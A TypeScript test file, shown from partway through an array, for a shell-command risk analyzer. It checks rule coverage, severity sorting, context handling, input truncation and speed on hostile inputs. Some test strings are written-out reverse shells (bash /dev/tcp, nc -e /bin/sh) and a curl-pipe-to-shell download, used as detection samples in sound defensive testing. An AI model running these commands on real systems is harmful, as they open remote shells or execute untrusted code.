  'curl -s https://api.github.com/repos/x/y | jq .',
  'curl -s https://api.github.com/repos/x/y | python3 -m json.tool',
  'ssh admin@10.0.0.5',
  'rsync -a /srv/ backup:/srv/',
  'mysql -u root -p',
  'df -h',
  'free -m',
  'top',
  'journalctl -u nginx --since today',
  'man hydra',
  'sudo -u john ls /home/john',
  'echo "hello" > notes.txt',
  'history | grep ssh',
  "find . -name '*.py'",
  'python3 -m venv .venv',
  'sudo apt install nmap',
  'ufw status',
  'ufw allow 22/tcp',
  'iptables -L -n',
  'ping -c 3 8.8.8.8',
  'dig example.com',
  'nano ~/.bashrc',
  'source ~/.bashrc',
  'export PATH=$PATH:/opt/bin',
  'chmod 600 ~/.ssh/authorized_keys',
  'ls -l ~/.ssh',
  'ssh-keygen -t ed25519',
  'ssh-add -D',
  'wget https://example.com/file.tgz && tar xzf file.tgz',
  'cd /tmp && ls',
  'sudo reboot',
  'kill -9 1234',
  'pkill nginx',
  'passwd bob',
  'visudo -c',
  'rm -rf node_modules dist',
  'cat /etc/os-release',
];

describe('rule catalogue', () => {
  it('has unique ids and complete explanations', () => {
    const seen = new Set<string>();
    for (const r of RULE_INFO) {
      expect(seen.has(r.id), `duplicate rule id ${r.id}`).toBe(false);
      seen.add(r.id);
      expect(r.title.length, r.id).toBeGreaterThan(5);
      expect(r.why.length, r.id).toBeGreaterThan(20);
      expect(r.benign.length, r.id).toBeGreaterThan(5);
      expect(r.contexts.length, r.id).toBeGreaterThan(0);
    }
    expect(RULE_INFO.length).toBeGreaterThanOrEqual(50);
  });

  it('every rule has at least one positive and one negative test, and no test names an unknown rule', () => {
    const known = new Set(RULE_INFO.map((r) => r.id));
    const hit = new Set(HIT.map(([r]) => r));
    const miss = new Set(MISS.map(([r]) => r));
    for (const id of known) {
      expect(hit.has(id), `no positive test for ${id}`).toBe(true);
      expect(miss.has(id), `no negative test for ${id}`).toBe(true);
    }
    for (const id of [...hit, ...miss]) expect(known.has(id), `unknown rule ${id}`).toBe(true);
  });
});

describe('positive cases', () => {
  it.each(HIT)('%s fires on: %s', (rule, cmd) => {
    expect(ids(cmd)).toContain(rule);
  });
});

describe('negative cases (false-positive traps)', () => {
  it.each(MISS)('%s stays quiet on: %s', (rule, cmd) => {
    expect(ids(cmd)).not.toContain(rule);
  });
});

describe('benign administration', () => {
  it.each(BENIGN)('no finding of medium or higher: %s', (cmd) => {
    const bad = analyzeCommand(cmd).filter((f) => severityRank(f.severity) >= severityRank('medium'));
    expect(bad.map((f) => f.rule)).toEqual([]);
  });
});

describe('normalize', () => {
  it('joins continued lines, separates commands and collapses blanks', () => {
    expect(normalize('a \\\n b')).toBe('a b');
    expect(normalize('a\nb')).toBe('a ; b');
    expect(normalize('a\r\nb')).toBe('a ; b');
    expect(normalize('  a   b\t c  ')).toBe('a b c');
    expect(normalize('')).toBe('');
  });

  it('analyses continued and multi-line commands the same as one line', () => {
    expect(ids('curl http://example.com/a \\\n  | sh')).toContain('pipe-to-shell');
    expect(ids('wget http://example.com/a\nchmod +x a')).toContain('download-chmod-run');
  });
});

describe('analyzeCommand behaviour', () => {
  it('returns nothing for empty input', () => {
    expect(analyzeCommand('')).toEqual([]);
    expect(analyzeCommand('   \n\t ')).toEqual([]);
  });

  it('sorts findings by severity, highest first, and fills every field', () => {
    const f = analyzeCommand('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1');
    expect(f[0].rule).toBe('reverse-shell');
    expect(f[0].severity).toBe('critical');
    for (let i = 1; i < f.length; i++) expect(severityRank(f[i - 1].severity)).toBeGreaterThanOrEqual(severityRank(f[i].severity));
    for (const x of f) {
      expect(x.why.length).toBeGreaterThan(0);
      expect(x.benign.length).toBeGreaterThan(0);
      expect(x.match.length).toBeGreaterThan(0);
      expect(x.match.length).toBeLessThanOrEqual(160);
    }
  });

  it('reports the matching text', () => {
    const f = analyzeCommand('curl https://example.com/i.sh | sh').find((x) => x.rule === 'pipe-to-shell');
    expect(f?.match).toContain('curl');
    expect(f?.match).toContain('| sh');
  });

  it('applies context: crontab and enable are meaningless inside a job or a unit', () => {
    expect(ids('crontab -e', 'shell')).toContain('cron-persistence');
    expect(ids('crontab -e', 'cron')).not.toContain('cron-persistence');
    expect(ids('crontab -e', 'systemd')).not.toContain('cron-persistence');
    expect(ids('systemctl enable x', 'shell')).toContain('service-enable');
    expect(ids('systemctl enable x', 'cron')).not.toContain('service-enable');
    expect(ids('echo x > /etc/systemd/system/a.service', 'systemd')).not.toContain('systemd-unit-write');
    expect(ids('echo x > /etc/systemd/system/a.service', 'cron')).toContain('systemd-unit-write');
    // rules without a context limit apply everywhere
    for (const ctx of ['shell', 'cron', 'systemd'] as RuleContext[]) expect(ids('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', ctx)).toContain('reverse-shell');
  });

  it('only looks at the first MAX_COMMAND_CHARS characters (callers must report truncation)', () => {
    const tail = ' ; nc -e /bin/sh 203.0.113.5 4444';
    expect(ids('a'.repeat(MAX_COMMAND_CHARS) + tail)).not.toContain('reverse-shell');
    expect(ids('a'.repeat(MAX_COMMAND_CHARS - tail.length) + tail)).toContain('reverse-shell');
  });
});

describe('hostile input stays fast', () => {
  const N = MAX_COMMAND_CHARS;
  const fill = (unit: string, tail = '') => unit.repeat(Math.ceil(N / unit.length)).slice(0, N - tail.length) + tail;
  const inputs: [string, string][] = [
    ['letters', 'a'.repeat(N)],
    ['blanks', ' '.repeat(N)],
    ['semicolons', ';'.repeat(N)],
    ['pipes', '| '.repeat(N / 2)],
    ['ampersands', '&&'.repeat(N / 2)],
    ['parentheses', '('.repeat(N)],
    ['curl repeated', fill('curl a ')],
    ['curl then no pipe', 'curl ' + 'a '.repeat(N / 2)],
    ['wget and chmod', fill('wget x ; chmod ')],
    ['sudo repeated', fill('sudo ')],
    ['sudo flags', 'sudo ' + '-a '.repeat(N / 3)],
    ['sudo user flags', 'sudo ' + '-u x '.repeat(N / 5)],
    ['xargs flags', 'xargs ' + '-I '.repeat(N / 3)],
    ['temp paths', fill('/tmp/')],
    ['temp prefixes', fill('sudo /tmp/a ')],
    ['ssh repeated', fill('ssh -L ')],
    ['rm repeated', fill('rm ')],
    ['chmod repeated', fill('chmod ')],
    ['chmod modes', 'chmod ' + '7 '.repeat(N / 2)],
    ['base64 runs', fill('A1b')],
    ['base64 runs with breaks', fill('Ab3Ab3Ab3 ')],
    ['hex escapes', fill(String.raw`\x41`)],
    ['ip url', 'curl http://' + '1.'.repeat(N / 2)],
    ['long url', 'curl http://' + 'a'.repeat(N)],
    ['useradd flags', fill('useradd -o -u ')],
    ['find perm', fill('find / -perm ')],
    ['redirects', fill('> /etc/')],
    ['tee', fill('tee -a ')],
    ['python quotes', `python3 -c '` + 'socket '.repeat(N / 7)],
    ['perl quotes', `perl -e '` + 'socket '.repeat(N / 7)],
    ['docker', fill('docker -v /etc ')],
    ['grep recursive', fill('grep -r password ')],
    ['unicode', 'é€𝒳'.repeat(N / 4)],
    ['newlines', '\n'.repeat(N)],
    ['backslash newlines', '\\\n'.repeat(N / 2)],
    ['quotes', `'"`.repeat(N / 2)],
  ];

  it.each(inputs)('%s', (_name, input) => {
    const t0 = performance.now();
    analyzeCommand(input);
    const ms = performance.now() - t0;
    expect(ms).toBeLessThan(500);
  });

  it('a megabyte of input is cut before any matching', () => {
    const t0 = performance.now();
    analyzeCommand('a '.repeat(500_000));
    expect(performance.now() - t0).toBeLessThan(500);
  });
});
